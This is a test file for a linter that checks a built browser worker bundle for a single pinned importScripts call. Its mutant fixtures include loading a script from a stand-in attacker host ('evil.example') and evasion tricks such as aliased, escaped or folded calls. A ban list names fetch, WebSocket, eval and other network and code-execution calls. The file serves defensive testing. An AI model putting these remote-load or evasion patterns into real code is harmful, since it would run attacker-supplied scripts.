import { createHash } from "node:crypto";
import { describe, expect, it } from "vitest";
import {
  analyzeOffscreenBundle,
  analyzePyWorkerBundle,
  builtPyWorkerLint,
  type CompilerIdentity,
  EXPECTED_EXEMPTIONS,
  lintOffscreenBundle,
  lintPyWorkerBundle,
  OFFSCREEN_EXPECTED_EXEMPTIONS,
  OFFSCREEN_PROFILE,
  PY_WORKER_EXPECTED_EXEMPTIONS,
  PY_WORKER_PROFILE,
  scanOffscreenBundle,
  TYPESCRIPT_PIN,
} from "../../scripts/offscreenAstLint.ts";
import { PY_ENGINE_URLS } from "../indexer/py/pyWorkerFiles.ts";

// pyWorker.js is judged by its own profile (ADR-0010 decision 5, founder condition C1: mutants and negative controls). The fixtures
// are minified-looking classic scripts; the real built file is linted by scripts/check-built.ts in CI.
const IMPORT = 'importScripts("/pyright/codebaxEngine.js","/pyright/typeshed-stdlib.js");';
const GLUE = "self.onmessage=e=>{self.postMessage(e.data,[])};";
const worker = (...parts: string[]): string => `(function(){"use strict";${parts.join("")}})();`;
const GOOD = worker(IMPORT, GLUE);
const fails = (src: string): string => {
  const errors = lintPyWorkerBundle(src);
  expect(errors.length).toBeGreaterThan(0);
  return errors.join("\n");
};

describe("pinned shape: the literals come from the shared constants", () => {
  it("uses the two pinned URLs in order", () => {
    expect(PY_ENGINE_URLS).toEqual(["/pyright/codebaxEngine.js", "/pyright/typeshed-stdlib.js"]);
    expect(IMPORT).toBe(`importScripts(${PY_ENGINE_URLS.map((u) => JSON.stringify(u)).join(",")});`);
  });
});

describe("pyWorker profile: positive", () => {
  it("accepts one importScripts of the two pinned literals and reports the count", () => {
    const a = analyzePyWorkerBundle(GOOD);
    expect(a.errors).toEqual([]);
    expect(a.evidence).toEqual(['exempt shape "pyworker-import-scripts": 1 (expected 1)']);
  });
  it("accepts the same call when the minifier writes the literals as substitution-free templates", () => {
    expect(
      lintPyWorkerBundle(worker("importScripts(`/pyright/codebaxEngine.js`,`/pyright/typeshed-stdlib.js`);", GLUE)),
    ).toEqual([]);
  });
  it("logs the file size, sha256 and the exemption count for CI", () => {
    const lines: string[] = [];
    expect(builtPyWorkerLint((l) => lines.push(l))(GOOD)).toEqual([]);
    expect(lines).toEqual([
      `pyWorker lint: file ${Buffer.byteLength(GOOD)} B, sha256 ${createHash("sha256").update(GOOD).digest("hex")}`,
      'pyWorker lint: exempt shape "pyworker-import-scripts": 1 (expected 1)',
    ]);
    expect(builtPyWorkerLint(() => {})(worker(GLUE)).length).toBeGreaterThan(0);
  });
});

describe("pyWorker profile: importScripts mutants (exactly one identity-bound call)", () => {
  const A = '"/pyright/codebaxEngine.js"';
  const T = '"/pyright/typeshed-stdlib.js"';
  const mutants: [string, string][] = [
    ["a second identical call", worker(IMPORT, IMPORT, GLUE)],
    ["a second call with other arguments", worker(IMPORT, 'importScripts("/other.js");', GLUE)],
    ["no call at all", worker(GLUE)],
    ["reordered arguments", worker(`importScripts(${T},${A});`, GLUE)],
    ["one argument only", worker(`importScripts(${A});`, GLUE)],
    ["an extra argument", worker(`importScripts(${A},${T},"/pyright/extra.js");`, GLUE)],
    ["a remote argument", worker(`importScripts(${A},"https://evil.example/e.js");`, GLUE)],
    ["a protocol-relative argument", worker(`importScripts(${A},"//evil.example/e.js");`, GLUE)],
    ["a relative (no leading slash) argument", worker(`importScripts("pyright/codebaxEngine.js",${T});`, GLUE)],
    ["a variable argument", worker(`var u=${T};importScripts(${A},u);`, GLUE)],
    ["a concatenated argument", worker(`importScripts("/pyright/"+"codebaxEngine.js",${T});`, GLUE)],
    ["a template argument with a substitution", worker(`importScripts(${A},\`/pyright/\${x}\`);`, GLUE)],
    ["a spread argument", worker(`importScripts(...[${A},${T}]);`, GLUE)],
    ["a member callee", worker(`self.importScripts(${A},${T});`, GLUE)],
    ["a parenthesized comma callee", worker(`(0,importScripts)(${A},${T});`, GLUE)],
    ["an optional call", worker(`importScripts?.(${A},${T});`, GLUE)],
    ["a construct expression", worker(`new importScripts(${A},${T});`, GLUE)],
    ["an alias of the function", worker(`var f=importScripts;f(${A},${T});`, GLUE)],
    ["a shadowing function declaration", worker(`function importScripts(){}`, IMPORT, GLUE)],
    ["a shadowing parameter", worker(`(function(importScripts){importScripts(${A},${T})})(x);`, GLUE)],
    ["a bracket access", worker(`self["importScripts"](${A},${T});`, GLUE)],
    ["a folded name", worker(`self["import"+"Scripts"](${A},${T});`, GLUE)],
    ["a mentioned name string", worker(IMPORT, `var n="importScripts";`, GLUE)],
  ];
  it.each(mutants)("fails %s", (_name, src) => {
    fails(src);
  });
  it("names the importScripts reference in the message for a non-pinned call", () => {
    expect(fails(worker(`importScripts("/x.js");`, GLUE))).toContain("importScripts");
  });
});

describe("pyWorker profile: escapes and nesting", () => {
  const A = "/pyright/codebaxEngine.js";
  const T = "/pyright/typeshed-stdlib.js";
  it("treats an identifier written with a unicode escape as the same name: one such call passes, a second call fails", () => {
    const escaped = `\\u0069mportScripts("${A}","${T}");`;
    expect(lintPyWorkerBundle(worker(escaped, GLUE))).toEqual([]);
    fails(worker(escaped, IMPORT, GLUE));
  });
  it("accepts a literal whose escape evaluates to the same URL and fails one that evaluates to another", () => {
    expect(lintPyWorkerBundle(worker(`importScripts("\\u002fpyright/codebaxEngine.js","${T}");`, GLUE))).toEqual([]);
    fails(worker(`importScripts("\\u002fpyright/codebaxEngine.jz","${T}");`, GLUE));
    fails(worker(`importScripts("\\u002f\\u002fevil.example/e.js","${T}");`, GLUE));
  });
  it("fails a second call inside a nested function, and globalThis.importScripts", () => {
    fails(worker(IMPORT, `function g(){importScripts("${A}","${T}")}`, GLUE));
    fails(worker(IMPORT, `var h=()=>{importScripts("${A}","${T}")};`, GLUE));
    fails(worker(`globalThis.importScripts("${A}","${T}");`, GLUE));
    fails(worker(IMPORT, `globalThis.importScripts("${A}","${T}");`, GLUE));
  });
});

describe("pyWorker profile: the ban list and classic-script rules", () => {
  const banned: [string, string][] = [
    ["fetch", 'fetch("/x");'],
    ["XMLHttpRequest", "new XMLHttpRequest();"],
    ["WebSocket", 'new WebSocket("wss://x");'],
    ["a new Worker of its own file", 'new Worker("/pyWorker.js");'],
    ["a Worker reference", "var W=Worker;"],
    ["SharedWorker", 'new SharedWorker("/x.js");'],
    ["eval", "eval(x);"],
    ["indirect eval", "(0,eval)(x);"],
    ["new Function", 'new Function("return 1");'],
    ["Function call", 'Function("return 1")();'],
    ["a .constructor read", "x.constructor('return 1')();"],
    ["WebAssembly", "WebAssembly.instantiate(b);"],
    ["sendBeacon", "navigator.sendBeacon(u);"],
    ["EventSource", "new EventSource(u);"],
    ["Image", "new Image();"],
    ["a folded fetch", 'self["fe"+"tch"](u);'],
    ["a node: module name", 'var m="node:fs";'],
    ["a string timer", 'setTimeout("x()",0);'],
    ["a dynamic import()", 'import("/x.js");'],
    ["a static import", 'import x from "./x.js";'],
    ["a re-export", 'export * from "./x.js";'],
    ["an export", "export const x=1;"],
    ["an export list", "var x=1;export{x};"],
    ["import.meta", "var u=import.meta.url;"],
    ["a tooling path", 'var p="tools/bench/x";'],
    ["the compiler marker createLanguageService", "var a={createLanguageService:1};"],
    ["the compiler marker SyntaxKind", "var a={SyntaxKind:1};"],
    ["the compiler version literal", `var v="${TYPESCRIPT_PIN.version}";`],
  ];
  it.each(banned)("fails %s next to a valid import", (_name, extra) => {
    fails(worker(IMPORT, GLUE, extra));
  });
  it("fails a file that does not parse", () => {
    expect(fails("function(")).toContain("cannot be verified");
  });
});

describe("per-profile exemption sets never leak across profiles", () => {
  const MARKERS = 'var a={createLanguageService:1,SyntaxKind:2};var v="5.9.3";';
  const PIN: CompilerIdentity = {
    version: TYPESCRIPT_PIN.version,
    librarySha256: TYPESCRIPT_PIN.librarySha256,
    lockIntegrity: TYPESCRIPT_PIN.lockIntegrity,
    consistentPath: true,
    bundledSha256: TYPESCRIPT_PIN.librarySha256,
  };

  it("the id sets are disjoint and exact (snapshot of the offscreen set and counts)", () => {
    expect(EXPECTED_EXEMPTIONS).toEqual({
      "node-core-extras": 1,
      "escapedText-eval": 2,
      "function-enum-member-name": 4,
      "function-enum-reverse-literal": 3,
      "function-name-argument": 4,
      "function-case-label": 1,
      "function-prototype-toString": 1,
      "superCall-destructure-direct": 1,
      "superCall-destructure-parent": 1,
    });
    expect(Object.keys(EXPECTED_EXEMPTIONS)).toHaveLength(9);
    expect(PY_WORKER_EXPECTED_EXEMPTIONS).toEqual({ "pyworker-import-scripts": 1 });
    expect(Object.keys(PY_WORKER_EXPECTED_EXEMPTIONS).filter((id) => id in EXPECTED_EXEMPTIONS)).toEqual([]);
    expect(OFFSCREEN_PROFILE.expected).toBe(OFFSCREEN_EXPECTED_EXEMPTIONS);
    expect(OFFSCREEN_EXPECTED_EXEMPTIONS).toEqual({ ...EXPECTED_EXEMPTIONS, "offscreen-py-worker-construct": 1 });
    expect(Object.keys(PY_WORKER_EXPECTED_EXEMPTIONS).filter((id) => id in OFFSCREEN_EXPECTED_EXEMPTIONS)).toEqual([]);
    expect(PY_WORKER_PROFILE.expected).toBe(PY_WORKER_EXPECTED_EXEMPTIONS);
  });

  it("cross-profile mutant: an importScripts call in the offscreen chunk fails, trusted compiler or not", () => {
    for (const id of [PIN, undefined]) {
      const a = analyzeOffscreenBundle(`${MARKERS}${IMPORT}`, id);
      expect(a.errors.join("\n")).toContain("reference to importScripts");
    }
    expect(lintOffscreenBundle(IMPORT)).toEqual(["offscreen bundle: reference to importScripts"]);
    expect(
      scanOffscreenBundle(IMPORT, TYPESCRIPT_PIN.version, OFFSCREEN_PROFILE).findings.map((f) => f.exemption),
    ).toEqual([undefined]);
  });

  it("the pyWorker shape is recognised only by the pyWorker profile", () => {
    const found = scanOffscreenBundle(IMPORT, TYPESCRIPT_PIN.version, PY_WORKER_PROFILE).findings;
    expect(found.map((f) => f.exemption)).toEqual(["pyworker-import-scripts"]);
  });

  it("cross-profile mutant: the compiler shapes are not honoured in pyWorker.js", () => {
    const shapes = [
      'db=new Set(["node:sea","node:sqlite","node:test","node:test/reporters"]);',
      "function Yt(e){return e.escapedText===`eval`}",
      "e[e.Function=16]=`Function`;",
      "var o=Function.prototype.toString.call(e);",
      "function g(e){let{constructor:i,superCall:a}=r;return[f(i),f(a)]}",
    ];
    for (const shape of shapes) {
      expect(scanOffscreenBundle(shape, TYPESCRIPT_PIN.version, PY_WORKER_PROFILE).findings.length).toBeGreaterThan(0);
      expect(
        scanOffscreenBundle(shape, TYPESCRIPT_PIN.version, PY_WORKER_PROFILE).findings.every(
          (f) => f.exemption === undefined,
        ),
      ).toBe(true);
      fails(worker(IMPORT, GLUE, shape));
    }
  });

  it("an importScripts call together with a valid compiler fixture still fails in the offscreen profile (counts and the call)", () => {
    const errors = lintOffscreenBundle(`${MARKERS}${IMPORT}`, PIN).join("\n");
    expect(errors).toContain("reference to importScripts");
    expect(errors).toContain("found 0, expected");
  });
});
